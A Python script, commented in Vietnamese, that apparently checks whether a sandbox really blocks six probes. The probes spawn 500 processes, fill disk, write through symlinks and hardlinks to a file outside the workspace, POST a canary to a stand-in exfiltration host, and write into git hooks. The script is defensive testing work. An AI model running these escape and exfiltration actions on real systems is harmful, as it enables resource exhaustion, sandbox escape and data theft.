"""Kiểm định kết quả "blocked": chạy đúng hành động của từng probe nhưng KHÔNG nuốt lỗi.
In một dòng JSON: {"probe", "outcome", "step", "errno", "strerror", ...}. Có giới hạn như probe gốc.
Dùng: python3 validate_blocked.py <fork|disk|symlink|hardlink|exfil|hook>
Biến môi trường: D24_OUTSIDE, D24_WORKSPACE, D24_HOOKS_DIR, D24_EXFIL_URL, D24_CANARY
"""
import errno, json, os, subprocess, sys, urllib.error, urllib.request

OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
HOOKS = os.environ.get("D24_HOOKS_DIR", os.path.join(os.path.dirname(WORKSPACE), ".git", "hooks"))
URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
CANARY = os.environ.get("D24_CANARY", "LOGIX_CANARY_0000000000000000")


def err(e, **kw):
    n = getattr(e, "errno", None)
    return {"outcome": "error", "errno": errno.errorcode.get(n, n), "strerror": getattr(e, "strerror", None) or str(e), **kw}


def fork():
    procs = []
    try:
        for _ in range(500):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return {"outcome": "ok", "spawned": len(procs)}
    except OSError as e:
        return err(e, spawned=len(procs))
    finally:
        for p in procs:
            p.kill(); p.wait()


def disk():
    for d in ["/tmp", WORKSPACE]:
        probe = os.path.join(d, ".d24_write_test")
        try:
            open(probe, "wb").write(b"x"); os.remove(probe); path = os.path.join(d, "d24_fill.bin"); break
        except OSError:
            continue
    else:
        return {"outcome": "error", "strerror": "không có chỗ ghi"}
    written = 0
    try:
        with open(path, "wb") as f:
            for _ in range(256):
                f.write(os.urandom(1 << 20)); f.flush(); written += 1
        return {"outcome": "ok", "path": path, "mb_written": written}
    except OSError as e:
        return err(e, path=path, mb_written=written)
    finally:
        if os.path.isfile(path): os.remove(path)


def link(make, name):
    link_path = os.path.join(WORKSPACE, name)
    try:
        try:
            make(OUTSIDE, link_path)
        except OSError as e:
            return err(e, step="tạo link")
        try:
            before = os.path.getsize(OUTSIDE)
            with open(link_path, "a") as f: f.write("x")
            return {"outcome": "ok", "step": "ghi xuyên link", "outside_size_before": before, "outside_size_after": os.path.getsize(OUTSIDE)}
        except OSError as e:
            return err(e, step="ghi xuyên link")
    finally:
        if os.path.lexists(link_path): os.remove(link_path)


def exfil():
    try:
        r = urllib.request.urlopen(URL, data=CANARY.encode(), timeout=3)
        return {"outcome": "ok", "http_status": r.status}
    except urllib.error.HTTPError as e:
        return {"outcome": "error", "kind": "HTTPError", "http_status": e.code, "strerror": str(e)}
    except urllib.error.URLError as e:
        r = e.reason
        return {"outcome": "error", "kind": "URLError", "reason_type": type(r).__name__,
                "errno": errno.errorcode.get(getattr(r, "errno", None), getattr(r, "errno", None)), "strerror": str(r)}
    except OSError as e:
        return err(e, kind=type(e).__name__)


def hook():
    m = os.path.join(HOOKS, "d24_probe_marker"); existed = os.path.lexists(m)
    try:
        open(m, "a").write("x"); return {"outcome": "ok"}
    except OSError as e:
        return err(e)
    finally:
        if not existed and os.path.lexists(m): os.remove(m)


ACTIONS = {"fork": fork, "disk": disk, "symlink": lambda: link(os.symlink, "evil_symlink"),
           "hardlink": lambda: link(os.link, "evil_hardlink"), "exfil": exfil, "hook": hook}
name = sys.argv[1]
print(json.dumps({"probe": name, **ACTIONS[name]()}, ensure_ascii=False))
